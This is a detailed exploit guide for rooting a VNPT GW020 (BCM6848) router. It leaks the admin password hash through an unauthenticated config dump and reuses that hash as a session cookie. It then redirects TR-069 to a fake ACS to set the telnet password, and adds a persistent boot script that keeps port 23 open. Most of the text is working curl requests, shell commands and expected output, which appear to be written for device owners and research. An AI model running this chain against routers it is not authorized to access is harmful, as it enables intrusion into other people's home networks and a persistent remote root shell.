# VNPT GW020 (BCM6848): Telnet root access

This guide turns a stock VNPT GW020 (non-H) router into a root shell (uid 0)
over Telnet on the LAN.

Tested on: GW020 non-H (Broadcom BCM6848, firmware `G2.16A.07RTMP2` (not tested for newer firmware)).

What you get at the end:

```
$ telnet 192.168.1.1
Login: admin
Password: your_new_password
 > sh
BusyBox v1.17.2 ... built-in shell (ash)
# cat /proc/self/status | grep Uid
Uid:    0       0       0       0
```

---

## 1. Overview

| Step | What it does | Needs UART? |
|---|---|---|
| 1 | Get an admin web session on the modem | no |
| 2 | Point the modem's TR-069 client to your computer | no |
| 3 | Run the fake ACS to set the console/telnet password | no |
| 4 | Log in on the UART console and open a root shell | one time only |
| 5 | Open TCP 23, start telnetd, add a boot script | one time only |
| 6 | Use telnet from your computer | no |

Steps 4 and 5 are the one-time bootstrap and are needed only when the modem
does not have `/etc/rc3.d/S99telnetd.sh` yet. After step 5, every later login
and password change goes through Telnet or the web UI.

---

## 2. Glossary

| Term | Meaning |
|---|---|
| TR-069 / CWMP | The protocol the modem uses to talk to its Auto Configuration Server. Its settings are named `tr69c*` (`tr69cAcsURL`, `tr69cInformInterval`, ...). |
| ACS | Auto Configuration Server: the HTTP server the modem calls. We run our own small one on your computer. |
| `sessionKey` | A number embedded in web pages such as `tr69confg.html`. The web UI requires it on config-change requests. It is single-use and expires in under 10 minutes. |
| `AdminPasswordHash` | Password hash the web UI login checks. |
| `AdminTelnetPasswordHash` | Password hash the UART console and telnet login check. |
| SHA-1 hex | 40 lowercase hex characters: `printf '%s' 'your_new_password' \| sha1sum` gives `your_new_password_hex`. |
| UART | The serial console pins on the board. Connect a CH340/CH341 USB-serial adapter, Linux device `/dev/ttyUSB0`, 115200 8N1. |
| `cmsCli` | The modem command prompt (` > `) you get after console/telnet login. It runs each line through the shell; type `sh` for a full root shell. |
| `telnetd` | The Telnet server binary (`/bin/telnetd`). |
| `LAN_DROP_CHAIN` | iptables chain that blocks LAN access to tcp/udp 21, 22, 69 and 23 by default. |

---

## 3. Before you start

### 3.1. Find your computer's IP address

Run this command to see which local IP your computer uses to reach the modem:

```sh
ip route get 192.168.1.1
# 192.168.1.1 dev eth0 src 192.168.1.4 ...
```

The number after `src` is `YOUR_IP` (here `192.168.1.4`). Or list your IPv4
addresses directly and look for a `192.168.1.x` address:

```sh
ip -4 addr show | grep 192.168.1.   # should list an address in 192.168.1.0/24
```

A few rules:

- `YOUR_IP` must be in the modem's LAN subnet (`192.168.1.x`). Do not pick
  `127.0.0.1`, a docker bridge (`172.17.x.x`), or a VPN address.
- The cable runs from a modem LAN port (LAN1, LAN2, ...) to your computer.
- No `192.168.1.x` address shown? Let the modem hand out a DHCP lease, or add a
  static address yourself (replace `eth0` with your interface name):

  ```sh
  sudo ip addr add 192.168.1.4/24 dev eth0
  ```

The modem also needs to reach TCP port 8080 on this address. If you run a
firewall, allow it:

```sh
sudo ufw allow 8080/tcp
```

Now check the link and set the shell variables used for the rest of the guide.
Replace `your_new_password` with the password you want:

```sh
ping -c1 192.168.1.1

MODEM=192.168.1.1
YOUR_IP=192.168.1.4        # the src address from ip route get above
NEW_PASS='your_new_password'
```

Last step: compute the SHA-1 hash.

```sh
printf '%s' "$NEW_PASS" | sha1sum
# your_new_password_hex  -
```

### 3.2. Tools and files

- Tools: `curl`, `python3`, `sha1sum` (coreutils), and a telnet client
  (`telnet` or `nc`).
- For steps 4 and 5 only: a CH340/CH341 USB-serial adapter wired to the modem
  UART, and `pyserial` (`pip install pyserial`) if you use the Python example.
- Repo files used below:
  - `exploit/gw020_cwmp_acs.py`: fake ACS server.
  - `exploit/gw020_telnet_run.py`: helper that logs in over Telnet and runs a command.

---

## 4. Step 1: Get an admin web session

The web UI is served by the modem at `http://192.168.1.1`. After a login, the
browser sends the cookie `Authorization=Crypt <AdminPasswordHash>` on every
request. That value is the password hash stored in the modem's config. The
modem only compares the cookie with the hash, so the hash itself works as a
session token: anyone who has it can open an admin session without typing a
password. This step gets you that session. Treat the hash like a password.

1. Dump the config:

   ```sh
   curl -s -H "Host: $MODEM" "http://$MODEM/dumpcfg.cmd" -o dumpcfg.html
   grep -ao 'AdminPasswordHash[^<]*' dumpcfg.html
   ```

   Two things to know about this request:

   - the `Host: $MODEM` header is required. Without it the modem serves the
     "Connection Lost" portal page instead of the normal web UI;
   - the dump answers without a login only right after the modem boots, before
     the first web login. If `dumpcfg.html` is empty, reboot the modem and try
     again.

2. Copy the hash from the `grep` output into `TOK`:

   ```sh
   TOK='your_web_password_hash'
   ```

3. Request the TR-069 page with the cookie. If the reply contains a
   `sessionKey`, the session works:

   ```sh
   curl -s -H "Host: $MODEM" -H "Cookie: Authorization=Crypt $TOK" \
     "http://$MODEM/tr69confg.html" -o tr69page.html
   grep -o "var sessionKey='[0-9]*'" tr69page.html
   # var sessionKey='1234567890'
   ```

   The `sessionKey` is a one-time value that the web UI requires on config
   changes. Step 2 uses it.

If you know the web password, you can skip the hash and log in like a normal
user: use the browser form, or send the cookie the form sets,
`Cookie: Authorization=Basic $(printf '%s %s' admin 'your_web_password' | base64)`.

---

## 5. Step 2: Point the modem's TR-069 client to your computer

The modem runs a TR-069 client (`tr69c`) that connects to the ACS URL in its
config. On a factory unit this is the ISP's server. We change it to
`http://$YOUR_IP:8080`, where the fake ACS listens in step 3.

`tr69confg.html` contains a single-use `sessionKey`. The web UI requires it on
every config change.

```sh
SK=$(sed -n "s/.*var sessionKey='\([0-9]*\)'.*/\1/p" tr69page.html)
echo "sessionKey=$SK"
```

Send the change:

```sh
curl -s -H "Host: $MODEM" -H "Cookie: Authorization=Crypt $TOK" \
  "http://$MODEM/tr69confg.cgi?tr69cInformEnable=1&tr69cInformInterval=10&tr69cAcsURL=http%3A%2F%2F$YOUR_IP%3A8080&tr69cAcsUser=admin&tr69cAcsPwd=acspass&tr69cConnReqUser=admin&tr69cConnReqPwd=connpass&tr69cNoneConnReqAuth=1&tr69cDebugEnable=0&tr69cBoundIfName=LAN&sessionKey=$SK" -o /dev/null
```

Parameters:

| Parameter | Purpose |
|---|---|
| `tr69cAcsURL=http%3A%2F%2F$YOUR_IP%3A8080` | New ACS URL (URL-encoded). |
| `tr69cInformEnable=1`, `tr69cInformInterval=10` | Send an Inform every 10 seconds. The factory default interval is 21600 s. |
| `tr69cAcsUser`, `tr69cAcsPwd` | Credentials the modem sends to the ACS. The fake ACS accepts any value. |
| `tr69cConnReqUser`, `tr69cConnReqPwd`, `tr69cNoneConnReqAuth` | Connection Request settings. Not used in this guide. |
| `tr69cDebugEnable=0` | No debug logging. |
| `tr69cBoundIfName=LAN` | Send TR-069 traffic out the LAN interface. Without this the client binds to the WAN interface and cannot reach your computer. |
| `sessionKey` | Single-use value from `tr69confg.html`. If the request fails, reload `tr69confg.html` for a new one. |

After this, the modem POSTs `cwmp:Inform` to `http://$YOUR_IP:8080` every 10
seconds, or on its retry schedule.

---

## 6. Step 3: Set the AdminTelnetPasswordHash field with the fake ACS

`exploit/gw020_cwmp_acs.py` is an HTTP server that speaks the CWMP (SOAP)
protocol the modem expects. On the first `Inform` it sends `SetParameterValues`:

```
InternetGatewayDevice.X_BROADCOM_COM_LoginCfg.AdminTelnetPasswordHash = your_new_password_hex
```

`AdminTelnetPasswordHash` is the password field checked by the UART console and
`telnetd`. The value must be the lowercase SHA-1 hex of the password; the script
computes it from its argument.

Run it (it listens on `0.0.0.0:8080`):

```sh
python3 exploit/gw020_cwmp_acs.py "$NEW_PASS"
```

Expected output:

```
console password: your_new_password -> sha1 your_new_password_hex
listening on 0.0.0.0:8080
INFORM id=...
SEND SetParameterValues InternetGatewayDevice.X_BROADCOM_COM_LoginCfg.AdminTelnetPasswordHash = your_new_password_hex
SetParameterValuesResponse Status=0
```

`Status=0` means the modem accepted the value and stored it; it survives a
reboot. From now on the UART console and Telnet use `admin` plus
`your_new_password`.

If no INFORM arrives within a minute or two:

- Check the ACS URL stored in the modem: fetch `tr69confg.html` again and look
  at `grep -o "acsURL.value = '[^']*'" tr69confg.html`.
- Check `ip -4 addr` shows `$YOUR_IP`.
- Check port 8080 is free: `ss -ltnp | grep 8080`.
- `tr69c` backs off after failed connections (17 s, 32 s, 67 s, ...). Wait for
  the next attempt.

To change the password later, run the script again with a new value. Steps 4
and 5 are already done by then. This script changes the console/telnet password
only; the web admin password is a different field (`AdminPasswordHash`).

---

## 7. Step 4: One-time UART login

Skip this step and step 5 if `/etc/rc3.d/S99telnetd.sh` already exists on the
modem (for example if Telnet already gives you a shell).

UART is needed on a stock modem because there is no network console:

- `LAN_DROP_CHAIN` drops tcp/udp 21, 22, 69 and 23, so port 23 is unreachable.
- `/bin/telnetd` is a CMS service that is not started at boot.
- The web UI only changes settings; it gives no shell.

Step 3 has set the console password. Log in with it on the serial console.

Wiring (3 wires, no VCC):

```
modem TX  -> adapter RX
modem RX  -> adapter TX
modem GND -> adapter GND
```

Serial settings: 115200 8N1. On Linux the adapter is `/dev/ttyUSB0`. Open it
with `picocom -b 115200 /dev/ttyUSB0` or `screen /dev/ttyUSB0 115200`.

```
Login: admin
Password: your_new_password
 > sh

BusyBox v1.17.2 (2022-03-10 17:35:00 ICT) built-in shell (ash)
Enter 'help' for a list of built-in commands.

# cat /proc/self/status | grep Uid
Uid:    0       0       0       0
```

The `#` prompt is a root shell in BusyBox ash.

Rules for this console:

- Type the username only after `Login:` and the password only after
  `Password:`. Anything typed at the wrong prompt counts as a login attempt; an
  extra Enter becomes an empty username.
- Three failed logins: the console prints
  `Authorization failed after trying 180 times!!!.` and sleeps 180 seconds.
  Wait, or reboot the modem to clear it.
- `cmsCli` logs out after an idle period and shows `Login:` again.
- Do not run the cmsCli `passwd` command from a script: it holds the CMS MDM
  lock until reboot.

---

## 8. Step 5: Bootstrap port 23 and make it permanent

Run these commands in the root shell from step 4.

### 8.1. Allow TCP 23 in the firewall

```sh
iptables -I LAN_DROP_CHAIN 1 -p tcp --dport 23 -j ACCEPT
```

### 8.2. Start the server

`-m 0` is required:

```sh
/bin/telnetd -m 0 > /dev/null 2>&1 &
```

Check:

```sh
ps | grep telnetd      # telnetd -m 0
cat /proc/net/tcp      # a line ending in :0017 with state 0A (LISTEN)
```

From your computer:

```sh
nc -v 192.168.1.1 23
# GPON ONT
# ...
# Login:
```

Why `-m 0`: telnetd is a CMS service and attaches to the shared memory segment
created at boot (shmid 0, the same one `tr69c` and `omcid` use). Without
`-m 0` it exits with `oalShm_init: Could not attach to shmId=...` /
`Could not initialize MDM, ret=9002`. A failed start can leave
`CMS MDM lock is held by possible dead process (pid=0)` in the log until
reboot.

### 8.3. Make it permanent

The root filesystem is read-only at boot (UBIFS). Remount it read-write:

```sh
mount -o remount,rw ubi:rootfs_ubifs /
```

Create `/etc/rc3.d/S99telnetd.sh` with the content below (copy the block as it
is). The background loop runs every 10 seconds: it re-adds the port-23 ACCEPT
rule if missing (the CMS firewall rebuilds its rules on link events) and
restarts telnetd if it died.

```sh
cat > /etc/rc3.d/S99telnetd.sh <<'EOF'
#!/bin/sh
(
while true; do
  if ! iptables -L LAN_DROP_CHAIN -n 2>/dev/null | grep ACCEPT | grep -q "tcp dpt:23"; then
    iptables -I LAN_DROP_CHAIN 1 -p tcp --dport 23 -j ACCEPT 2>/dev/null
  fi
  if ! ps | grep -v grep | grep -q "telnetd -m 0"; then
    /bin/telnetd -m 0 >/dev/null 2>&1 &
  fi
  sleep 10
done
) >/dev/null 2>&1 &
exit 0
EOF
chmod +x /etc/rc3.d/S99telnetd.sh
sync
reboot
```

Why this runs at boot: `/etc/inittab` runs `bcm_boot_launcher start`, which
runs every `/etc/rc3.d/S*` script with `start`. The script starts the
background loop and exits.

Keep the check pattern exact: `"telnetd -m 0"`, not `telnetd`. With plain
`telnetd`, `grep` matches the script's own command line
(`/etc/rc3.d/S99telnetd.sh`) and telnetd is never started.

After the reboot, from your computer `nc -v 192.168.1.1 23` shows the `Login:`
banner and `admin` / `your_new_password` works.

---

## 9. Step 6: Log in over the network

From your computer:

```sh
telnet 192.168.1.1
# Login: admin
# Password: your_new_password
#  > sh
# echo ok
```

Or with the helper:

```sh
GW020_PASS="$NEW_PASS" python3 exploit/gw020_telnet_run.py 'cat /proc/self/status | grep Uid'
# Uid:    0       0       0       0
```

The helper logs in, enters `sh`, runs the command and prints the output. It
reads the password from `GW020_PASS`.
The cmsCli prompt also accepts these commands before `sh`: `help`, `pwd`,
`dumpeid`, `dumpmdm`, `mdm`, `save`, `reboot`, `ps`, `cat`, `tftp`, `ping`,
`ifconfig`, `passwd`, `restoredefault`, `cfgupdate`, `swupdate`.

## 10. Troubleshooting

| Symptom | Cause | Fix |
|---|---|---|
| `SetParameterValuesResponse Status=0` but console/telnet says `Login incorrect` | wrote `AdminPassword` (wrong field) | set `...LoginCfg.AdminTelnetPasswordHash` to lowercase sha1 hex |
| `Authorization failed after trying 180 times!!!.` on console | 3 failed logins, then 180 s sleep | wait about 180 s or reboot |
| `Login:` and `Password:` on the same line | a username is already pending from earlier input | send junk to fail it, then wait for a clean `Login:` |
| `/dumpcfg.cmd` returns an empty reply | the dump only answers before the first web login | reboot the modem and retry |
| no INFORM from the modem | wrong ACS URL, wrong IP, port busy, or backoff | check `acsURL.value` in `tr69confg.html`, check `$YOUR_IP`, free port 8080, wait for the retry |
| port 23 times out or refused | DROP rule active or telnetd not running | `iptables -I LAN_DROP_CHAIN 1 -p tcp --dport 23 -j ACCEPT`; `/bin/telnetd -m 0 &` |
| `oalShm_init: Could not attach to shmId=...`, `Could not initialize MDM, ret=9002` | telnetd started without `-m 0` (or with `-m 32769`) | run `/bin/telnetd -m 0` |
| `CMS MDM lock is held by possible dead process (pid=0)`, `ssk:error ... updateLinkStatus_igd` flood | telnetd crashed while holding the CMS MDM lock | reboot (clears it), then start with `-m 0` only |
| after reboot telnet is gone | rootfs was read-only, so the S99 script was not written | `mount -o remount,rw ubi:rootfs_ubifs /`, rewrite the script, `chmod +x`, `sync` |
| S99 script runs but telnetd never starts | `grep telnetd` matches the script's own name | use the exact pattern `"telnetd -m 0"` |

---

## 11. Reverting

From a root shell:

```sh
rm -f /etc/rc3.d/S99telnetd.sh
ps | grep "S99telnetd"          # find the watchdog loop PID
kill <watchdog_pid> <telnetd_pid>
iptables -D LAN_DROP_CHAIN -p tcp --dport 23 -j ACCEPT
sync
```

- Set the console password back with the fake ACS: run
  `python3 exploit/gw020_cwmp_acs.py 'the_old_password'`.
- Restore the ACS URL: send the `tr69confg.cgi` request again with
  `tr69cAcsURL` set to the original ISP URL (or turn the modem off and use
  `restoredefault`).
- `/etc/rc3.d/S99telnetd.sh` stays on the UBIFS until you delete it. A factory
  reset or a rootfs reflash removes it as well.

---

## 12. Technical reference

- `exploit/gw020_cwmp_acs.py`: fake CWMP ACS. Sets
  `InternetGatewayDevice.X_BROADCOM_COM_LoginCfg.AdminTelnetPasswordHash` to
  `sha1_hex(password)` on the first Inform. See the file header.
- `exploit/gw020_telnet_run.py`: connects to port 23, logs in as `admin`,
  enters `sh`, runs a command and prints the output.

Reverse-engineering quick reference (live UBIFS rootfs, build G2.16A.07RTMP2):

- `cmsCli_authenticate`: `libcms_cli.so` `0x4e30`
- `cmsDal_authenticate`: `libcms_dal.so` `0x12ec8`
- `cmsUtil_pwEncrypt`: `libcms_util.so` `0x10fc8` (EVP_sha1, lowercase hex)
- LoginCfg struct: `+0x04 AdminUserName`, `+0x14 AdminPasswordHash`,
  `+0x18 AdminTelnetPassword`, `+0x1c AdminTelnetPasswordHash`,
  `+0x20 SupportUserName`, `+0x30 SupportPasswordHash`
- `/bin/telnetd`: CMS entity EID_TELNETD=6; auth via
  `cmsCli_authenticate(cmsDal_getNetworkAccessMode_igd(6,...), 600)`;
  needs `-m 0` (shmid 0, created by `ssk` at boot)
- iptables chain `LAN_DROP_CHAIN` (jumped from INPUT); DROPs tcp/udp 21, 22,
  69, 23
- Boot: `/etc/inittab` sysinit → `bcm_boot_launcher start` →
  `/etc/rc3.d/S* start`; rootfs `ubi:rootfs_ubifs` is ro, remount rw first
- TR-069 parameters used: `tr69cInformEnable`, `tr69cInformInterval`,
  `tr69cAcsURL`, `tr69cAcsUser`, `tr69cAcsPwd`, `tr69cConnReqUser`,
  `tr69cConnReqPwd`, `tr69cNoneConnReqAuth`, `tr69cDebugEnable`,
  `tr69cBoundIfName`, `sessionKey` (single-use, from `tr69confg.html`)
